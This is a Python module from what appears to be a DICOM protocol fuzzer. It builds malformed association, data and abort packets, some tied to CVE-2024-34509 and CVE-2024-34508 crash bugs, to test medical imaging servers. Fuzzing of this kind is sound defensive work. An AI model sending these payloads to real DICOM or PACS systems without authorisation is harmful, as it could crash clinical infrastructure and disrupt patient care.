# SPDX-License-Identifier: GPL-2.0-only
from ._common import *

# =============================================================================
# Protocol Attacks - Target DICOM network stack
# =============================================================================

class ProtocolAttacks:
    """
    Attacks targeting DICOM network protocol.

    Uses Scapy packets for full protocol control when available.
    All methods return AttackResult for a uniform interface.
    """

    @staticmethod
    def malformed_protocol_version(version: int = 0xFFFF) -> AttackResult:
        """A-ASSOCIATE-RQ with invalid protocol version."""
        pkt = DICOM() / A_ASSOCIATE_RQ(
            protocol_version=version,
            called_ae_title='TARGET',
            calling_ae_title='ATTACKER',
        )
        payload = raw(pkt)
        return AttackResult(
            name='malformed_protocol_version',
            category='protocol',
            payload=payload,
            description=f'A-ASSOCIATE-RQ with protocol version {version:#x}',
            expected_behavior='Target should reject invalid version',
            metadata={'version': version},
        )

    @staticmethod
    def oversized_pdu(size: int = 0x100000) -> AttackResult:
        """PDU with declared length far exceeding data."""
        header = struct.pack('!BBL', 0x01, 0x00, size)
        body = b'X' * 100
        payload = header + body
        return AttackResult(
            name='oversized_pdu',
            category='protocol',
            payload=payload,
            description=f'PDU declares {size:#x} bytes, only 100 present',
            expected_behavior='Target should detect length mismatch',
            metadata={'declared_size': size,
                      'bug_class': 'pdu-length-overdeclared'},
        )

    @staticmethod
    def undersized_pdu() -> AttackResult:
        """PDU with declared length smaller than data."""
        header = struct.pack('!BBL', 0x01, 0x00, 10)
        body = b'X' * 1000
        payload = header + body
        return AttackResult(
            name='undersized_pdu',
            category='protocol',
            payload=payload,
            description='PDU declares 10 bytes, 1000 present',
            expected_behavior='Target should detect length mismatch',
            metadata={
                'coverage_scope': 'pdu-length-handling',
                'bug_class': 'length-vs-content-mismatch',
                'declared_length': 10, 'actual_length': 1000,
            },
        )

    @staticmethod
    def invalid_pdu_type(pdu_type: int = 0xFF) -> AttackResult:
        """PDU with unknown type code."""
        payload = struct.pack('!BBL', pdu_type, 0x00, 4) + b'\x00' * 4
        return AttackResult(
            name='invalid_pdu_type',
            category='protocol',
            payload=payload,
            description=f'PDU with unknown type {pdu_type:#x}',
            expected_behavior='Target should reject unknown PDU type',
            metadata={'pdu_type': pdu_type},
        )

    @staticmethod
    def truncated_association() -> AttackResult:
        """A-ASSOCIATE-RQ truncated mid-packet."""
        full = raw_associate_rq(
            'TARGET', 'ATTACKER', VERIFICATION_SOP_CLASS_UID)
        payload = full[:len(full) // 2]
        return AttackResult(
            name='truncated_association',
            category='protocol',
            payload=payload,
            description='A-ASSOCIATE-RQ truncated mid-packet',
            expected_behavior='Target should handle incomplete PDU',
            metadata={
                'coverage_scope': 'pdu-truncation',
                'bug_class': 'short-read',
            },
        )

    @staticmethod
    def pdata_without_association() -> AttackResult:
        """P-DATA-TF sent without prior association."""
        cmd = C_ECHO_RQ(message_id=1)
        pdv = PresentationDataValueItem(
            context_id=1,
            is_last=1, is_command=1,
            data=raw(cmd),
        )
        pkt = DICOM() / P_DATA_TF(pdv_items=[pdv])
        payload = raw(pkt)
        return AttackResult(
            name='pdata_without_association',
            category='protocol',
            payload=payload,
            description='P-DATA-TF without prior association',
            expected_behavior='Target should abort or ignore',
            metadata={
                'coverage_scope': 'association-state',
                'bug_class': 'unassociated-data',
            },
        )

    @staticmethod
    def double_association() -> AttackResult:
        """Two A-ASSOCIATE-RQ packets (second should fail).

        Uses a complete A-ASSOCIATE-RQ with Application Context, Presentation
        Context, and User Information so the peer accepts the first PDU and
        transitions to Sta6 before the second A-ASSOCIATE-RQ arrives.
        """
        pdu1 = raw_associate_rq(
            'TARGET', 'ATTACKER', VERIFICATION_SOP_CLASS_UID)
        pdu2 = pdu1
        return AttackResult(
            name='double_association',
            category='protocol',
            payload=pdu1 + pdu2,
            description='Two A-ASSOCIATE-RQ packets (second should fail)',
            expected_behavior='Target should reject second association',
            metadata={'steps': [pdu1, pdu2]},
        )

    @staticmethod
    def overlong_ae_title() -> AttackResult:
        """A-ASSOCIATE-RQ with AE title > 16 chars."""
        pkt = DICOM() / A_ASSOCIATE_RQ(
            called_ae_title=b'X' * 20,  # Should be max 16
            calling_ae_title='ATTACKER',
        )
        payload = raw(pkt)
        return AttackResult(
            name='overlong_ae_title',
            category='protocol',
            payload=payload,
            description='A-ASSOCIATE-RQ with AE title > 16 chars',
            expected_behavior='Target should reject overlong AE title',
            metadata={
                'coverage_scope': 'ae-title-handling',
                'bug_class': 'fixed-field-overflow',
                'target_field': 'Called AE Title',
            },
        )

    @staticmethod
    def null_ae_titles() -> AttackResult:
        """A-ASSOCIATE-RQ with null AE titles."""
        pkt = DICOM() / A_ASSOCIATE_RQ(
            called_ae_title=b'\x00' * 16,
            calling_ae_title=b'\x00' * 16,
        )
        payload = raw(pkt)
        return AttackResult(
            name='null_ae_titles',
            category='protocol',
            payload=payload,
            description='A-ASSOCIATE-RQ with null AE titles',
            expected_behavior='Target should reject null AE titles',
            metadata={
                'coverage_scope': 'ae-title-handling',
                'bug_class': 'empty-identity',
                'target_field': 'Called/Calling AE Title',
            },
        )

    @staticmethod
    def missing_application_context() -> AttackResult:
        """A-ASSOCIATE-RQ without Application Context item."""
        variable_items = [
            build_presentation_context_rq(1, VERIFICATION_SOP_CLASS_UID, [DEFAULT_TRANSFER_SYNTAX_UID]),
            build_user_information(max_pdu_length=16384),
        ]
        pkt = DICOM() / A_ASSOCIATE_RQ(
            called_ae_title='TARGET',
            calling_ae_title='ATTACKER',
            variable_items=variable_items,
        )
        payload = raw(pkt)
        return AttackResult(
            name='missing_application_context',
            category='protocol',
            payload=payload,
            description='A-ASSOCIATE-RQ without Application Context',
            expected_behavior='Target should reject missing context',
            metadata={
                'coverage_scope': 'association-variable-items',
                'bug_class': 'missing-mandatory-item',
            },
        )

    @staticmethod
    def duplicate_presentation_context_id() -> AttackResult:
        """A-ASSOCIATE-RQ with two Presentation Contexts using the same ID."""
        variable_items = raw_item(0x10, b'1.2.840.10008.3.1.1.1')
        variable_items += raw_presentation_context(
            CT_IMAGE_STORAGE_SOP_CLASS_UID, context_id=1)
        variable_items += raw_presentation_context(
            MR_IMAGE_STORAGE_SOP_CLASS_UID, context_id=1)
        variable_items += raw_user_information()
        payload = raw_associate_rq_with_items('STORESCP', 'C-SCARE-FZ', variable_items)
        return AttackResult(
            name='duplicate_presentation_context_id',
            category='protocol',
            payload=payload,
            description='A-ASSOCIATE-RQ reuses Presentation Context ID 1 for two SOP classes',
            expected_behavior='Target should reject duplicate presentation context IDs',
            metadata={'coverage_scope': 'association-presentation-context-id'},
        )

    @staticmethod
    def even_presentation_context_id() -> AttackResult:
        """A-ASSOCIATE-RQ with even Presentation Context ID."""
        payload = raw_associate_rq(
            'STORESCP', 'C-SCARE-FZ', CT_IMAGE_STORAGE_SOP_CLASS_UID,
            context_id=2)
        return AttackResult(
            name='even_presentation_context_id',
            category='protocol',
            payload=payload,
            description='A-ASSOCIATE-RQ uses even Presentation Context ID 2',
            expected_behavior='Target should reject non-odd presentation context IDs',
            metadata={'coverage_scope': 'association-presentation-context-id'},
        )

    @staticmethod
    def presentation_context_without_transfer_syntax() -> AttackResult:
        """A-ASSOCIATE-RQ with Abstract Syntax but no Transfer Syntax."""
        pc_payload = bytes([1, 0, 0, 0])
        pc_payload += raw_item(0x30, CT_IMAGE_STORAGE_SOP_CLASS_UID.encode('ascii'))
        variable_items = raw_item(0x10, b'1.2.840.10008.3.1.1.1')
        variable_items += raw_item(0x20, pc_payload)
        variable_items += raw_user_information()
        payload = raw_associate_rq_with_items('STORESCP', 'C-SCARE-FZ', variable_items)
        return AttackResult(
            name='presentation_context_without_transfer_syntax',
            category='protocol',
            payload=payload,
            description='A-ASSOCIATE-RQ Storage context has no Transfer Syntax item',
            expected_behavior='Target should reject incomplete presentation context',
            metadata={'coverage_scope': 'association-presentation-context-items'},
        )

    @staticmethod
    def tiny_max_pdu_length() -> AttackResult:
        """A-ASSOCIATE-RQ negotiates an impractically tiny Max PDU Length."""
        user_info = raw_item(0x51, struct.pack('!I', 1))
        payload = raw_associate_rq(
            'STORESCP', 'C-SCARE-FZ', CT_IMAGE_STORAGE_SOP_CLASS_UID,
            user_info_payload=user_info)
        return AttackResult(
            name='tiny_max_pdu_length',
            category='protocol',
            payload=payload,
            description='A-ASSOCIATE-RQ offers Maximum Length of one byte',
            expected_behavior='Target should reject or safely clamp tiny Max PDU Length',
            metadata={'coverage_scope': 'association-user-information'},
        )

    @staticmethod
    def pdu_length_mismatch(inflate_by: int = 10000) -> AttackResult:
        """A-ASSOCIATE-RQ with length field inflated."""
        pdu = raw_associate_rq(
            'TARGET', 'ATTACKER', VERIFICATION_SOP_CLASS_UID)

        actual_len = struct.unpack('!I', pdu[2:6])[0]
        payload = pdu[:2] + struct.pack('!I', actual_len + inflate_by) + pdu[6:]
        return AttackResult(
            name='pdu_length_mismatch',
            category='protocol',
            payload=payload,
            description=f'PDU length inflated by {inflate_by}',
            expected_behavior='Target should detect length mismatch',
            metadata={'inflate_by': inflate_by,
                      'bug_class': 'pdu-length-overdeclared'},
        )

    @staticmethod
    def abort_injection() -> AttackResult:
        """A-ABORT packet for injecting mid-session."""
        pkt = DICOM() / A_ABORT(source=0, reason_diag=0)
        payload = raw(pkt)
        return AttackResult(
            name='abort_injection',
            category='protocol',
            payload=payload,
            description='A-ABORT packet for mid-session injection',
            expected_behavior='Target should handle abort cleanly',
            metadata={
                'coverage_scope': 'association-teardown',
                'bug_class': 'unsolicited-abort',
            },
        )

    @staticmethod
    def wrong_context_id(context_id: int = 255) -> AttackResult:
        """P-DATA-TF with non-negotiated context ID."""
        cmd = C_ECHO_RQ(message_id=1)
        pdv = PresentationDataValueItem(
            context_id=context_id,
            is_last=1, is_command=1,
            data=raw(cmd),
        )
        pkt = DICOM() / P_DATA_TF(pdv_items=[pdv])
        payload = raw(pkt)
        return AttackResult(
            name='wrong_context_id',
            category='protocol',
            payload=payload,
            description=f'P-DATA-TF with context ID {context_id}',
            expected_behavior='Target should reject unknown context',
            metadata={'context_id': context_id},
        )

    @staticmethod
    def invalid_command_field() -> AttackResult:
        """DIMSE command with invalid command field (0xDEAD).

        Black-box analogue of the invalid-DIMSE-message segfault class:
        CVE-2024-34509 (dcmdata command-set parsing) and CVE-2024-34508
        (dcmnet DIMSE_parseCmdObject). Framed inside an established
        association sequence (A-ASSOCIATE-RQ -> P-DATA-TF -> A-RELEASE-RQ)
        so the PDU passes DUL Sta6 and reaches DIMSE_receiveCommand.
        """
        assoc = raw_associate_rq(
            'TARGET', 'ATTACKER', CT_IMAGE_STORAGE_SOP_CLASS_UID)
        cmd = C_STORE_RQ(
            affected_sop_class_uid=CT_IMAGE_STORAGE_SOP_CLASS_UID,
            affected_sop_instance_uid=DEFAULT_SOP_INSTANCE_UID,
            message_id=1,
        )
        cmd.command_field = 0xDEAD  # Invalid!
        pdv = PresentationDataValueItem(
            context_id=1, is_last=1, is_command=1, data=raw(cmd),
        )
        pdata = raw(DICOM() / P_DATA_TF(pdv_items=[pdv]))
        release = raw_release_rq()
        steps = [assoc, pdata, release]
        return AttackResult(
            name='invalid_command_field',
            category='protocol',
            payload=b''.join(steps),
            description='DIMSE command with invalid field 0xDEAD after association',
            expected_behavior='Target should reject invalid command without crashing',
            metadata={'cve': 'CVE-2024-34509', 'related_cve': 'CVE-2024-34508',
                      'steps': steps},
        )

    @classmethod
    def all(cls) -> Generator[AttackResult, None, None]:
        """Yield every protocol attack payload."""
        yield cls.malformed_protocol_version()
        yield cls.oversized_pdu()
        yield cls.undersized_pdu()
        yield cls.invalid_pdu_type()
        yield cls.truncated_association()
        yield cls.pdata_without_association()
        yield cls.double_association()
        yield cls.overlong_ae_title()
        yield cls.null_ae_titles()
        yield cls.missing_application_context()
        yield cls.duplicate_presentation_context_id()
        yield cls.even_presentation_context_id()
        yield cls.presentation_context_without_transfer_syntax()
        yield cls.tiny_max_pdu_length()
        yield cls.pdu_length_mismatch()
        yield cls.abort_injection()
        yield cls.wrong_context_id()
        yield cls.invalid_command_field()
